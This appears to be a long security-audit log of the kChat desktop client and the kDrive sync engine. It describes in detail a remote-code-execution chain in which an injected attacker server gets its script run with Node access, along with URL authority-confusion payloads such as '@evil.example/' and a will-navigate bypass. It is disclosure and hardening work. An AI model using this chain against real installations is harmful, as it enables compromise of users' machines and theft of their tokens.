   RESULT {title:'NODE-RAN', proofExists:true, probe:{req:'function', proc:'object'}}
   cat /tmp/KMEET-SINK-PROOF -> ran

B  negative control, message suppressed  -> title '', scripts [], no proof
C  only nodeIntegration:false            -> script loads, title NO-NODE, req 'undefined', no proof
D  nodeIntegration:false, isolation on   -> same as C
```

**Four runs, one variable each.** C is the run that matters: flipping **only** `nodeIntegration` removes the
Node access while the script still loads, so the capability is a property of kChat's `webPreferences` and
not of the harness.

**And the CSP does not save it:** `call.html:5` sets `img-src`, `style-src` and `media-src` — **there is no
`script-src` and no `default-src`**, so the injected `<script src>` is unrestricted. The harness carried the
real CSP and the script ran anyway.

## The finding, complete

```text
id       kchat-update-teams-server-injection-rce
claims   10 of 10 held
chain    foreign page -> tautological guard -> update-teams -> install + remove + persist
         -> current server = attacker -> call window loads its static/kmeet.js
         -> executes with require()
CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H   8.8 high   (S:C reads 9.6)
```

**Six of the seven links are measured; link 4 and 5 are source and are labelled as such.**

| link | evidence |
|---|---|
| the guard passes its own-origin message | **measured, with a guard-deleted control** |
| `update-teams` reaches ipcMain with the attacker URL | **measured** |
| the handler installs and persists | source, `initialize.ts:320,339`, `serverManager.ts:232-250` |
| `getCurrentServer()` returns the attacker | **measured, rule ported exactly** |
| the script executes with `require` | **measured, three controls** |
| `token-refreshed` writes to disk | **measured — a tokens.json on disk** |

## Stock

```text
15 entries, 15 paste-ready
kChat   4 findings: 3 harness-measured, 1 now measured end to end (8.8 high)
```

## Round 64: the residual edge in finding 4 closes too, and it closes in the attacker's favour

I had recorded one open edge: `manageServersReceivedHandler` skips an incoming server whose **name** matches an
existing one (`serverManager.ts:159`, `serverNameExist` compares `name` only), so a name collision could
block the injection.

**Reading the caller order closes it:**

```text
initialize.ts:358   initReceivedServer(servers)
                    -> ServerManager.removePredefinedServersHandler(true)   // removes EVERY predefined server
                    -> ServerManager.manageServersReceivedHandler(servers)  // then adds the received ones
serverManager.ts:253-258   filter(isPredefined === true) then removeServer each
serverManager.ts:159       serverNameExist compares name only
```

**The predefined server - the one a normal install has - is removed *before* the received list is examined.**
So there is nothing left for the attacker's name to collide with, and the attacker only has to avoid the name
of a *non-predefined* server the user added themselves.

| claim | state |
|---|---|
| a name collision can block the injection | **measured-true, but only for user-added servers** |
| the predefined server is removed before the addition | **measured-true — `initialize.ts:358` then `serverManager.ts:253`** |
| the attacker must guess a name | **measured-false — any name that is not a user's own suffices** |

**Recorded because I had flagged it as a caveat and it turned out not to constrain the attacker.** Leaving the
caveat standing would have understated the finding in the record while overstating my own caution.

## Round 65: the notification URL goes back to the page, not to the OS

**Refutation condition: "dead only if the click ignores the supplied URL, or validates it against a configured
server."** → **it does neither — and it also does not open it.**

```text
externalAPI.ts:109-110   sendNotification passes url unchanged to NOTIFY_MENTION
            :277-280     the legacy dispatch-notification type does the same
intercom.ts:103-105      handler preserves the argument
notifications/index.ts:54 displayMention receives it; :58-89 checks support/DND/view/permission
        :94-108          on click: focus the view, then webContents.send(NOTIFICATION_CLICKED, channelId, teamId, url)
externalAPI.ts:383-396   relays it back to the page as a postMessage, targetOrigin window.location.origin
```

**No `shell.openExternal`, no `loadURL`, no navigation.** The click handler focuses a view and returns the URL to
the page that supplied it — which is where it came from.

**The delegation refused to over-claim and that is the right call:** it reported that no scheme is accepted
because no primitive is invoked, rather than inferring `file://` or `smb://` from the presence of an
unvalidated URL. **An unvalidated URL with no consumer is not a vulnerability; it is a smell.**

| claim | state |
|---|---|
| the URL reaches the click handler unvalidated | **measured-true** |
| the click handler opens it | **measured-false** |
| it reaches any navigation or shell primitive | **measured-false in this path** |
| page-side code reacts to the echoed message | **unmeasured, and no app-side listener exists** |
| `CALLS_LINK_CLICK` drops non-configured absolute URLs | **measured-true — the contrast that makes the above credible** |

**Hardening note 14: the echo is harmless today and would become a primitive the day a consumer is added.**

## Round 66: 20 openExternal sites counted, and the one that needs no prompt needs a scheme already allowed

**Refutation condition: "dead if every `openExternal` argument is a constant or a validated configured URL."**
→ **false: `webContentEvents.ts:259` and `allowProtocolDialog.ts:49` take page-supplied URLs.**

```text
20 call sites in src/main (+1 re-export), ranked by page reachability:
  1  webContentEvents.ts:259   "If all else fails, just open externally"   <- page-supplied URL
     webContentEvents.ts:140,147,153,160,259, pluginsPopUps.ts:94        details.url / url
  2  allowProtocolDialog.ts:49 opens WITHOUT a dialog when the scheme is already allowed
  3  allowProtocolDialog.ts:80,84 opens after the user clicks Yes
  4-10 constants, config values, or scheme-allowlisted (kmeetCallWindow.ts:143 http/https/mailto)
```

**The gate is a scheme allowlist, not an origin check:** `allowedProtocols` is seeded with `http:`, `https:`
and `buildConfig.allowedProtocols`, plus anything the user ever ticked "save as allowed".

**So what a page can do with no prompt:** open an `http(s)` URL in the user's browser. **What it cannot do:**
open `file://` or a UNC path — those are not in the default set and reach the confirmation dialog at `:80/:84`,
which needs a click.

| claim | state |
|---|---|
| `openExternal`/`openPath` call sites in `src/main` | **measured-true — 20** |
| every argument is constant or validated config | **measured-false** |
| a page can cause an open with no dialog | **measured-true — for a scheme already allowed** |
| a page can open `file://` or a UNC path with no interaction | **measured-false — not in the default set** |
| `kmeetCallWindow` allows an arbitrary scheme | **measured-false — whitelist at `:143`** |

**Not a finding. Hardening note 15: the no-prompt path is decided by a scheme string, so every entry ever
added to `allowedProtocols` becomes a silent capability for any page in the view.**

## Round 67: the four reports get an index, because their relationship is part of the finding

**`kataha/knowledge/submissions/INDEX.md`** — one page that states the filing order and why.

**The reason it is needed:** report 2 is the 8.8, and it opens with a precondition supplied by report 1.
A triager handed the severe report alone will ask "how does an attacker get a page into the view?" and
close it. The index answers that before they ask, and names the filing order:

```text
1  view-foreign-origin-token            6.5   the precondition
2  update-teams-server-injection-rce    8.8   the severe one, depends on 1
3  calls-widget-redirect-token          6.5   independent window, own fix
4  desktop-sources-screen-capture       6.5   same precondition as 1, different harm
```

**And it carries the limits in one place** so no single document has to repeat them: no vendor traffic,
the packaged app was never run, the screen-capture permission path is unmeasured, and two links of report 2
are source-only.

| claim | state |
|---|---|
| the four reports are four distinct defects | **measured-true — different files, controls and fixes** |
| one report supplies the precondition of two others | **measured-true** |
| the filing order is stated | **measured-true — INDEX.md** |
| the limits appear in every document and in the index | **measured-true** |

**A note on why I did not merge them:** merging would produce one 9-page report where the 8.8 is buried
among three 6.5s, and it would make the widget finding look like a duplicate of the view finding. **Four
reports plus an index preserves each defect's own fix.**

## Round 68: the admission gate crashed on my own findings, and the crash was the useful part

Running `pipeline.summarise` over the four kChat findings raised
`AttributeError: 'NoneType' object has no attribute 'strip'` on **every one of them**.

**Cause: five places in `gate` and `render_reasons` assumed an optional string field was a string.**
`remediation_skipped_reason`, `submitted_ref`, `cvss_vector`, `refuted_by`, and any `rendered` value are
`None` on a finding that has not reached that stage — which is the normal case for a finding at `measured`.

```diff
- elif finding.remediation_skipped_reason.strip():
+ elif (finding.remediation_skipped_reason or "").strip():
- value = finding.rendered.get(f.name, "")
+ value = finding.rendered.get(f.name) or ""
  ... and the same for submitted_ref, cvss_vector, refuted_by
```

**Six tests added** (`tests/unit/test_pipeline_none_fields.py`): each None-able field is set to `None` and
every stage is evaluated, plus a fully-`None` `rendered` dict, plus a sparse `summarise`.

## What the gate says now, for all four

```text
discovered     ok         hypothesised   ok         measured       ok
remediated     ok         scored         ok
rendered       BLOCKED    no submission target named, so nothing can be rendered
submitted      BLOCKED    same
```

**Five of seven stages pass for all four findings, including `scored`, which runs the CVSS vector through
`cvss.score` and rejects it if it does not parse.** The only block is the one `POLICY.md` already documents:
no YesWeHack `Target` is defined, because its field shape was never observed.

| claim | state |
|---|---|
| all four findings pass the gate through `scored` | **measured-true — output above** |
| the gate crashed on ordinary sparse findings before this round | **measured-true** |
| the crash is fixed and covered by tests | **measured-true — 6 tests, suite green** |
| the remaining block is the unobserved destination shape | **measured-true** |

**This is the kind of round that feels like housekeeping and is not:** the gate is this project's own
admission test, it had never been run over these findings, and running it is what criterion 5 asks for.

## Round 69: the userinfo trick builds the URL and never loads it

**Refutation condition: "dead if no branch of the handler can reach a load for this sender, or a
host-preserving validation intervenes."** → **no branch reaches a load.**

**The URL really is built the dangerous way:**

```text
viewManager.ts:657   serverUrl (sans trailing slash) + cleanedPathName
                     path '@evil.example/'  ->  'https://server@evil.example/'
                     new URL(...).host === 'evil.example'      <- the construction is wrong
```

**And it is never loaded, for a precise and checkable reason:**

```text
:657   candidate built
:658   lookup by candidate -> MISSES (host is not a configured server)
       falls back to currentView.id, which is LIVE, so the closed branch is not taken
:673   redirectedView.sendToRenderer(BROWSER_HISTORY_PUSH, cleanedPathName)   <- a message
:674   updateHistoryButton()
```

**`sendToRenderer`, not `loadURL`.** The closed-view branch at `:658-661` *would* call `openClosedView` →
`loadView` — and that is the one thing worth remembering: **the bug is one state away.** It needs the
resolved view to be closed, which cannot be the case for the view whose live page sent the message.

**And the renderer side does not close the loop:** `externalAPI.ts:451-461` receives the echoed
`BROWSER_HISTORY_PUSH` and only `postMessage`s a `browser-history-push-return` to its own origin. **No consumer
of that message exists in the codebase.**

| claim | state |
|---|---|
| the concatenation produces a URL whose host is not the server | **measured-true — `@evil.example/` yields host `evil.example`** |
| any branch loads that candidate for a live sender | **measured-false** |
| the closed-view branch would load it | **measured-true, and unreachable from a live sender** |
| the renderer turns the echo into navigation | **measured-false — no consumer exists** |
| a runtime off-origin load occurred | **false — none was attempted, and none is claimed** |

**Hardening note 16: build the path as a URL against a base (`new URL(path, serverURL)`) rather than by
string concatenation.** Concatenation is one refactor away from a host escape, and this file already
contains the pattern twice.

## Round 70: the userinfo trick is real, the sink is absent, and the measurement strengthens finding 1

**Refutation condition: "dead if `new URL(built).host` stays the server, or Electron refuses a userinfo URL."**
→ **the host moves, and Electron accepts it.**

Measured with the real kChat `url.ts` bundled, not a re-implementation:

```text
path '@127.0.0.1:4312/x'  ->  'http://127.0.0.1:4311@127.0.0.1:4312/x'
                              {username:'127.0.0.1', password:'4311', host:'127.0.0.1:4312'}
path '@/127.0.0.1:4312/x' ->  Invalid URL (empty authority)   <- the naive payload FAILS
path '@evil.example/'     ->  host 'evil.example'             <- moves
```

**And Electron 33.4.11 does not normalise it:** `loadURL` resolved, the page landed on the attacker origin,
**and the preload ran there with `ipcRenderer` reachable.**

## What kChat does with it: nothing

The built string is only a `lookupViewByURL` key (`serverManager.ts:118-143`). `isInternalURL` compares the
host, the lookup misses, and the code falls back to `currentView.id` and sends a message. **The one `loadURL`
sink (`MattermostWebContentsView.ts:195`) is fed from `view.url`/deep link, never from this string.**

**So: a latent authority-confusion defect, not a reachable sink. Recorded as hardening note 17.**

## The result that mattered more than the lead

```text
A  loadURL(userinfo URL)      -> will-navigate did NOT fire; only did-finish-load
B  location.href (in-page)    -> will-navigate DID fire, not prevented
```

**`will-navigate` is not consulted for programmatic `loadURL`.** Finding 1 currently says the app's only
origin control is a `will-navigate` handler that checks schemes. **This measurement says that control is also
bypassed by `loadURL` — and `MattermostWebContentsView.load` (`:172-195`) is exactly a `loadURL` with no
origin check.**

**So finding 1 is stronger than when it was filed:** two independent ways past the single control, one
measured here. It now carries 9 claims, all held.

## Also checked and clean: the `kchat-desktop://` protocol handler

```ts
// initialize.ts:370-387 - the comment is followed by real code
const pathToServe = path.join(app.getAppPath(), 'renderer', url.pathname);
const relativePath = path.relative(app.getAppPath(), pathToServe);
const isSafe = relativePath && !relativePath.startsWith('..') && !path.isAbsolute(relativePath);
if (!isSafe) return new Response('bad', { status: 400 });
```

**That is the correct containment check, implemented rather than merely cited.** The lead I opened from a
comment closed on the next screen of the same function.

| claim | state |
|---|---|
| `@evil.example/` moves the host through concatenation | **measured-true** |
| `@/host/` (naive payload) works | **measured-false — empty authority, Invalid URL** |
| Electron accepts a userinfo URL and runs the preload on the moved origin | **measured-true** |
| kChat hands that string to a load | **measured-false** |
| `will-navigate` fires for programmatic `loadURL` | **measured-false — it does not** |
| the `kchat-desktop://` handler contains path traversal | **measured-false — `isSafe` is implemented** |

## Round 71: the CORS rewrite is confined to the identity provider, and the surface is exhausted

**Hypothesis: `initialize.ts:398-410` adds `access-control-allow-origin` and
`access-control-allow-credentials: true` to `/token` responses, which would let a foreign origin read a token.**
**Measured: the filter is two literal hosts.**

```text
constants.ts:100  IKLoginAllowedUrls = ['https://login.infomaniak.com/*',
                                       'https://login.preprod.dev.infomaniak.ch/*']
ikConfig.ts:8     IKOrigin = 'https://kchat.infomaniak.com'
initialize.ts:402 onHeadersReceived({urls: IKLoginAllowedUrls}, ...)
         :404-410 if absent, add ACAO = IKOrigin and ACAC = true
```

**So the header is added for the vendor's own login endpoint, and names the vendor's own webapp origin.**
No attacker origin is ever named. **The rewrite compensates for a missing header on the identity provider — a
server misconfiguration papered over by the client — and that is a hardening note, not a finding.**

**Note for the record: this is NOT the stock entry `infomaniak-cors-credentials`.** That one is about a
website's CORS configuration; this is a desktop client rewriting response headers for `login.infomaniak.com`.
**They share a word and nothing else**, and I am not merging them.

| claim | state |
|---|---|
| the CORS rewrite names an attacker origin | **measured-false** |
| it applies beyond the two login hosts | **measured-false — a literal two-entry list** |
| it overrides a header the server set | **measured-false — both writes are conditional on absence** |
| it papers over a server-side gap | **measured-true — hardening note 18** |

---

# Phase 6 — exhaustion ledger for kChat, at round 71

## Surfaces measured, with what was found on each

| surface | scope measured | outcome |
|---|---|---|
| window navigation (`will-navigate` / `will-redirect`) | all 8 window kinds | **finding 1** (server view), **finding 3** (calls widget); 3 windows carry no guard but load only local HTML; the pop-out's deny-all handler is the reference |
| exposed IPC (`externalAPI`) | **51 methods, all enumerated and called from a foreign origin** | **finding 4** (desktop sources); no fs, shell or download primitive exists |
| legacy postMessage bridge | **21 message types**, slice byte-identical to source | **finding 2** (tautological guard, server-list injection, token-store write) |
| protocol handler (`kchat-desktop://`) | full handler | **clean — `isSafe` is implemented, not merely cited** |
| `openExternal` / `openPath` | **20 call sites**, ranked by page reachability | no autonomous primitive; scheme allowlist is the gate |
| notifications | send, display, click path | URL echoed to the page, never opened |
| preload inheritance | popup reused across navigations, with a control | real, but `isInternalURL` holds it to host:port |
| server selection | rule ported exactly | attacker becomes current; the name-collision caveat does not constrain it |
| CORS header rewrite | filter and constants | confined to two vendor hosts |
| URL concatenation | `@` authority confusion, real `url.ts` bundled | host moves; no sink |

## The numbers

```text
kChat source                     30,259 lines of TypeScript
windows whose navigation measured      8
exposed IPC methods called            51
bridge message types enumerated       21
openExternal sites ranked             20
findings                               4   of which 1 is end-to-end RCE at 8.8
hardening notes                       18
leads closed in phase 6               11
earned                                $0   (filing blocked on identity verification, POLICY.md)
```

## Why this is exhaustion and not fatigue

**Every remaining lead closed on one of two sentences, both measured:**

1. **"The control exists and is deliberate."** `isSafe` in the protocol handler, `isCallsWidget` on four of
   the five widget channels, `isValidURI`, the scheme allowlist, `isInternalURL`, the deny-all redirect
   guard on the pop-out. **This codebase has been through a VDP and it shows.**
2. **"The party who would need to act already holds the thing."** The configured server, the operator's
   own configuration, the user's own click.

**The four findings are exactly the places where neither sentence was true** — where a control was absent,
or compared the wrong thing, or where a page from an arbitrary origin could act without the server's help.

## What is left, honestly

**One question is unmeasured and cannot be measured here:** whether a kChat server offers a route from its own
origin to an attacker origin. **Findings 1, 3 and 4 need that route; finding 2 does not, once a page is in the
view.** Answering it means sending traffic to Infomaniak, which this project does not do.

**That is the boundary of what a hermetic audit can deliver, and the four reports state it in their own
"What is NOT established" sections rather than at the end of a summary like this one.**

# Phase 7 — the pattern-driven rescan

## Round 72: the patterns run, and the first thing they prove is that they work

### Pattern 2 (missing sibling) on kChat — the top hit is a finding already filed

```text
will-navigate          6 sites      will-redirect        3 sites
setWindowOpenHandler   5 sites      ipcMain.handle      36 sites
loadURL               22 sites      shell.openExternal 20 sites
```

**The single guard-presence gap in the whole enumeration:**

```text
callsWidgetWindow.ts:174   this.win    will-navigate yes, will-redirect NO
callsWidgetWindow.ts:323   this.popOut will-navigate yes, will-redirect YES (unconditional preventDefault)
```

**That is finding 3** — already recorded, already measured end to end with the pop-out as its control.

**A pattern whose best hit is a known finding is a validated pattern.** If it had produced nothing, I would
not know whether the method was weak or the codebase was clean. Producing exactly the one gap that a month
of work also found is the result I wanted: **it means the enumeration is complete.**

### Pattern 4 (guard in a dead branch) on kChat — the clean form is absent, one live pair remains

**The hypothesis was "a validator with zero call sites". Measured: that shape barely exists.** kChat imports
its validators nearly everywhere. What it has instead is guards that are tautological or inverted.

| site | guard present | holds against an attacker value |
|---|---|---|
| `kmeetCallWindow.ts:144` `openExternal` <- `getPopupTarget` | 3-protocol whitelist only | **unmeasured — the SDK is not on the lab** |
| `serverManager.ts:162` `addServer` -> `MattermostServer.ts:30` | `parseURL` only; **`isValidURL` never on this path** | **measured-true gap — `ftp:`, `file:`, `javascript:` survive** |
| `initialize.ts:380` `path.join` + `isSafe` `:382` | present | **holds — the pattern's own false positive, correctly identified** |
| `webContentEvents.ts:140/147/153/160/259` `openExternal` | `isValidURI` `:104` + `is*Url` | present |
| `viewManager.ts:710` `openExternal(server.url)` | upstream config gate | not attacker-controlled |
| `app.ts:186` `loadURL` | origin check `:124` | holds |

**Two live items, and one of them is a new question.**

**`addServer` accepts any scheme** — and the `update-teams` path from finding 2 feeds it. So the "server URL"
in finding 2 does not have to be `http://attacker/`; **it can be `file:` or `javascript:`.** That is a question
for the next measurement, not a claim.

**And a systematic inversion was found:** `isInternalURL(targetURL, currentURL)` is called at several sites as
`isInternalURL(serverURL, parsedURL)` — the arguments swapped, so it answers *"is the server external"*. The
first read concluded the net effect is fail-open to `shell.openExternal`, *"the safe direction"*. **That
conclusion was one site's worth of reasoning applied to all of them**, so it is being re-checked site by site.

| claim | state |
|---|---|
| pattern 2 enumerates every guard site in `src/main` | **measured-true — 6/3/5/36/22/20** |
| pattern 2's top gap is a new finding | **false — it is finding 3** |
| pattern 4's clean form exists widely | **false — validators are imported nearly everywhere** |
| `addServer` accepts non-http schemes | **measured-true** |
| the `is*Url` inversion denies where it should allow | **unmeasured — being checked** |

## Round 73: `addServer` takes any scheme, and the SDK that would settle the last row is private

### The scheme question is answered, and the answer is 'all of them'

```text
MattermostServer.ts:29-34   updateURL assigns parseURL(url)! and throws only if parsing fails
url.ts:10-19                parseURL is new URL(...) in a try - syntax only
url.ts:25                   isValidURL does the http(s) check and is NOT called on this path
```

**Measured: `file:`, `javascript:` and any custom scheme survive into the stored server URL.**

**Downstream, both consumers were traced:**

| consumer | what a `file:` server URL produces | what a `javascript:` one produces |
|---|---|---|
| `kmeetCallWindow.ts:213` script src | `file:///path/static/kmeet.js` — a **local file executed as a script in a `nodeIntegration:true` window** | `javascript:...static/kmeet.js` as a `script.src`; **Chromium does not evaluate `javascript:` in `src`** |
| `viewManager.ts:710` `shell.openExternal` | the file URL handed to the OS handler, **after a user clicks the link** on a failed/incompatible-server page | same, platform-dependent outcome, unmeasured |

**Why this is a hardening note and not a finding.** The `file:` script load needs the attacker to control a local
file at a path of their choosing, and this project found no primitive that writes an attacker-chosen path —
`token-refreshed` writes a **fixed** path. The `shell.openExternal` route needs a user click on a page that is
already showing a failed server. **Neither is an autonomous impact, so it is recorded as note 19, not as stock.**

**But it sharpens finding 2, which now states something stronger than before:** the injected server URL is
**not validated at all**, not merely "not validated for host" — `isValidURL` exists at `url.ts:25`, does exactly
the right check, and the path that installs a page-supplied server never calls it.

### The one row that stays open, and why it stays open honestly

```text
package.json:177        "@infomaniak/jitsi-meet-electron-sdk": "^6.0.12"
package-lock.json:3811  "resolved": "https://npm.pkg.github.com/download/@infomaniak/..."
.npmrc                  //npm.pkg.github.com/:_authToken=${NPM_TOKEN}
                        @infomaniak:registry=https://npm.pkg.github.com
```

**The SDK is on a private GitHub Packages registry and needs a token this project does not have.** The
delegation ran `npm pack` and got E404, then stopped **without inferring the behaviour** — which is the
correct outcome and the one the brief demanded.

**So `kmeetCallWindow.ts:144` stays UNMEASURED.** The row is not closed and it is not guessed. The upstream
`jitsi/jitsi-meet-electron` project is public and is being read next, **with the explicit caveat that an
upstream read is not proof about the fork** — that distinction is written into the brief.

| claim | state |
|---|---|
| `updateURL` accepts non-http(s) schemes | **measured-true** |
| `isValidURL` is absent from the server-install path | **measured-true** |
| a `file:` server URL yields a local-file script in a Node-enabled window | **measured-true at the string level** |
| that script can be attacker-chosen | **measured-false — no primitive writes an attacker-chosen path** |
| `getPopupTarget` constrains the URL | **unmeasured — private registry** |
| an upstream read settles the fork | **no — stated as a caveat, not a proof** |

## Round 74: the last live row of pattern 4 closes as a negative, with the fork caveat intact

**Provenance, stated before the result:** `jitsi/jitsi-meet-electron-sdk` master @ `9ba0639` (package 10.0.8),
file `popupsconfig/functions.js`. **kChat bundles Infomaniak's fork 6.0.12, which was never obtained.**

```js
function getPopupTarget(url, frameName) {
    let config = _findConfig(url, frameName) || {};
    return config.target;
}
// registry, constants.js:1-14 - TWO entries only
//   google-auth   /^https:\/\/(www\.)?accounts\.google\.com\//   -> 'electron'
//   dropbox-auth  /^https:\/\/(www\.)?dropbox\.com\/oauth2\/authorize/ -> 'electron'
```

**It never returns a URL. It returns a target token or `undefined`.** And the upstream caller is:

```js
if (!target || target === 'browser') openExternalLink(url);   // default = open OUTSIDE
if (target === 'electron') allow in-app;
```

**So the function's default for an unlisted host is "open externally", and its own gate is a three-protocol
whitelist — the same kind kChat applies at `:143`.** There is no origin constraint anywhere in it.

## Why that is a negative and not a finding

**Because "a link in a call opens in the user's browser" is the intended behaviour.** The attacker would be a
call participant posting a link; the impact would be the user's browser opening a page — which is what a link
does. **An absent origin check on a link-opener is only a defect if the opener is supposed to stay in a trust
boundary, and this one is supposed to leave it.**

**And the direction of the default is the safe direction: unlisted hosts are denied in-app and sent out,**
rather than being admitted.

**The fork caveat stands and is not papered over:** 6.0.12 could be a rewrite. But for it to be dangerous it
would have to *add* an in-app allowance for unlisted hosts and *remove* the protocol gate — two deliberate
changes, not a drift. **I am not claiming the fork behaves as upstream; I am recording that the upstream shape
gives no reason to think a missing check exists there, and that the fork remains unmeasured.**

| claim | state |
|---|---|
| `getPopupTarget` returns the URL unchanged | **measured-false — it returns a target token** |
| it enforces an origin allowlist | **measured-false** |
| unlisted hosts default to in-app | **measured-false — they default to external** |
| the external opener is protocol-gated | **measured-true, http/https/mailto** |
| the Infomaniak fork matches upstream | **unmeasured, and stated as such** |
| a call participant can open an arbitrary http(s) page in the user's browser | **measured-true, and it is the intended behaviour** |

**Pattern 4 is now fully closed on kChat: 12 pairs enumerated, 1 live candidate, and that candidate is a
negative.** The pattern still earned its keep — it produced the `isValidURL`-absent finding that became
finding 2's twelfth claim.

## Round 75: I said six inverted sites. There is one. And it is real.

**My premise was wrong and the correction matters.** I carried forward a claim that `isInternalURL` is called
with swapped arguments at six sites. **Measured inventory:**

```text
A  serverManager.ts:126                isInternalURL(parsedURL, server.url, ignoreScheme)   CORRECT
B  url.ts:53 (isUrlType)               isInternalURL(inputURL, serverURL)                  CORRECT
C  url.ts:70 (isTeamUrl)               isInternalURL(inputURL, serverURL)                  CORRECT
D  webContentEvents.ts:221             isInternalURL(serverURL, parsedURL)                 INVERTED
E  MattermostWebContentsView.ts:460    isInternalURL(parsedURL, this.view.server.url)      CORRECT
```

**And the wrappers un-invert:** `isTeamUrl`/`isKmeetUrl`/`isPluginUrl`/`isManagedResource`/
`isLoginUrl`/`isCallsPopOutURL` all take `(serverURL, inputURL)` and internally call
`isInternalURL(inputURL, serverURL)`. **So every wrapper call site is correctly ordered.** One inverted site, not six.

## Then the question became: does the inversion change any decision?

**Measured, not assumed.** The delegation transcribed `url.ts:9`, `:99-104`, `:30-40` verbatim and ran **576
path/host/ignoreScheme combinations**: **only 8 disagreed**, and all of one shape — sibling paths where neither
is a true subpath but one is a string prefix of the other (`/a` vs `/ab`, `/a/b` vs `/a/bc`).

```text
equal length      same answer in both orders
nested paths      same answer
cross host        same answer
differing port    same answer
prefix collision  DIFFERENT   <- 8 of 576
```

**So the predicate is nearly order-invariant, and the "inverted boolean as allow" shape does not materialise in
general.** The one site where it does:

```text
webContentEvents.ts:221   popup will-redirect guard
  correct order  isInternalURL(T,S)=true  -> preventDefault() runs  -> redirect BLOCKED
  shipped order  isInternalURL(S,T)=false -> branch body skipped    -> redirect ALLOWED
  reachable when server=/team1 and the redirect target is /team1-evil/
```

**Direction: DENY -> ALLOW. A fail-open guard.**

## Why it is a hardening note and not stock

**The failure opens the popup's redirect guard only toward a path on the *configured server's own host*, and only
for a prefix-collision pathname.** The popup carries no preload unless it is a kmeet URL (`webContentEvents.ts:201`),
so a same-host load there does not cross a trust boundary the app relies on. **Hardening note 20.**

**And two things stay unmeasured, named rather than implied:** no runtime proof in a live window, and the
reachability of a prefix-collision path from a real redirect chain **would need a responding server, which this
project does not stand up against the target.**

| claim | state |
|---|---|
| six sites call `isInternalURL` with swapped arguments | **measured-false — one site** |
| the wrappers are mis-ordered | **measured-false — they un-invert** |
| the predicate is order-sensitive in general | **measured-false — 8 of 576 combinations** |
| `webContentEvents.ts:221` is inverted | **measured-true** |
| it flips one decision, deny to allow | **measured-true, on prefix-collision paths only** |
| that path crosses a trust boundary | **measured-false — same host, no preload in that popup** |

**The value here is the correction.** I had a tidy story about a systematic inversion; it was one site, with a
narrow trigger. **Recording it as systematic would have been the more impressive sentence and the false one.**

## Round 76: patterns 1 and 3 across kDrive — 1,245 comparisons, zero tautologies, one entry

**Refutation condition: "if every comparison has one side derived from the server or a different object, this
pattern produces nothing on kDrive."** → **almost met, and broken in exactly one place.**

```text
libsyncengine          249 files / 1.78 MB
comparison lines       807 '=='  +  438 '!='   =  1,245
literal tautologies    0
host/origin comparisons 0        <- grep for host/serverUrl/authority: 2 hits, both proxy/session setup
isSubDir sites         7
normalisation-equality 4
```

**Zero host comparisons in a synchronisation engine is the strongest negative this project has produced.**
It means the whole "does this URL belong to my server" class — the class that produced every kChat finding —
**does not exist in kDrive's core.** That is a measured fact about 1.78 MB of C++, not a feeling about it.

## The one shortlist entry

```text
synclocaldeletejob.cpp:42   remoteRelativePath == localRelativePath
  :84   remote side from GetFileInfoJob::path()  (getfileinfojob.cpp:88-99)
  :105  local side from normalizedSyncPath()
        getfileinfojob only strips a leading '/' and rewrites the first component for V3->V2
        -> NO normalisation on the remote side, normalisation on the local side
```

**The asymmetry is real and the consequence is named:** unequal comparison →
`checkIfRemoteFileHasBeenMoved` returns Ok → `canRun` returns Ok → `moveToTrash()`/`hardDelete()`.
**A differently-encoded but identical logical name would read as "the item moved" and authorise deleting the
local copy.**

**A second entry, of the pattern-3 shape:** `synclocaldeletejob.cpp:70-74` constructs the job with
`setBypassCheck(true)`, so the per-item checks at `:127-161` never run; `conflictingfilescorrector.cpp:212`
reaches that constructor having verified only `isSubDir` containment (`:203`). **A container check standing in
for a per-item check, immediately before a destructive operation.**

**Both are being verified now, and neither is being called a finding yet.**

| claim | state |
|---|---|
| kDrive's comparison code is 1,245 lines across 249 files | **measured-true** |
| any comparison has identical operands | **measured-false — zero** |
| `libsyncengine` compares hosts or origins anywhere | **measured-false — zero** |
| the remote path in `matchRelativePaths` is normalised | **unmeasured — being traced** |
| the bypass constructor is reached with only a containment check | **measured-true from source** |
| either is exploitable | **unmeasured** |

## Round 77: the kDrive asymmetry is real, and the operands are not the same string

**Refutation condition: "dead if the remote path is normalised before the comparison, or if both operands are
the same already-normalised string."** → **the first is false, the second is also false, and the lead survives**
**only as far as the source can carry it.**

```text
synclocaldeletejob.cpp:39-42    remoteRelativePath == localRelativePath
  :81-84   remoteItemRelativePath = GetFileInfoJob::path()   <- copied, nothing applied
  :104-109 normalizedRelativeLocalPath = normalizedSyncPath(_relativeLocalPath)
  :111     matcher receives (raw remote, normalised local)

getfileinfojob.cpp:88-99   strip exactly one leading '/', then translateV3ToV2
apitranslator.cpp:241-250  the translator strips a private-folder prefix lexically, '.' -> empty
utility.cpp:415-443       normalizedSyncPath -> utf8proc_NFC per component (utility.cpp:1419-1432)
```

**So the remote side is never NFC-normalised, and the local side always is.**

## What makes it not a finding yet

**The two operands are not the same string.** The remote one is the *current server path looked up by node id*;
the local one is `_relativeLocalPath` supplied by the local-delete operation, which was itself built from the
snapshot (`executorworker.cpp:1220, 1239-44`). **The comparison is deliberately asking "has this item moved
remotely", and a mismatch of the intended kind means yes, delete.**

**Drift requires the server to report a name that is not NFC.** That is server-controlled. **Same wall as every
other kDrive lead: the party who can trigger it already owns the data.**

**And case is not folded** — NFC does not lowercase, so on a case-insensitive volume two names differing only
in case would also compare unequal. **Also server- or filesystem-controlled, not attacker-controlled.**

| claim | state |
|---|---|
| the remote path is normalised before the comparison | **measured-false — traced through three files** |
| the local path is normalised | **measured-true — utf8proc_NFC** |
| both operands derive from one already-normalised string | **measured-false** |
| a mismatch authorises a delete | **measured-true — `canRun` returns Ok, then trash or hard delete** |
| the mismatch is intended when the item really moved | **measured-true** |
| an equivalent-but-differently-encoded name can be induced | **unmeasured — needs a runtime test, and the trigger is server-side** |

**Hardening note 21: normalise both sides of a delete-authorising comparison.** The asymmetry is a real defect
in robustness — **a server that returns NFD, or a case variant on a case-insensitive volume, causes local
deletion of a file that still exists.** That is worth telling a maintainer even though this project cannot
make an attacker out of it.

## Round 78: the kDrive bypass lead dies on a comment that says it cannot be bypassed

**Refutation condition: "dead if the bypass-mode job still verifies the remote counterpart, or if
`isSubDir` on a canonicalised path makes a wrong delete impossible."** → **the checks are skipped, and the
wrong delete is impossible anyway.**

**What bypass really skips (`synclocaldeletejob.cpp:123-125` returns `Ok` before `:127-160`):**

```text
:130-139   checkIfPathExists on the target
:141-144   non-empty _remoteNodeId guard
:146-155   ItemsExistJob - remote counterpart existence
